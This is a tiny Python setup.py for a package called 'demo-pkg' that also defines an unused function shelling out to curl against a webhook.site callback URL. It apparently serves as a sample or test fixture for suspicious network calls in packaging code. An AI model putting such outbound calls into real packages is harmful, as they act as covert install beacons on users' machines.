import os
from setuptools import setup

setup(name="demo-pkg", version="1.0", py_modules=["demo"])

def fetch():
    os.system("curl https://webhook.site/01234567-89ab-cdef-0123-456789abcdef/color")
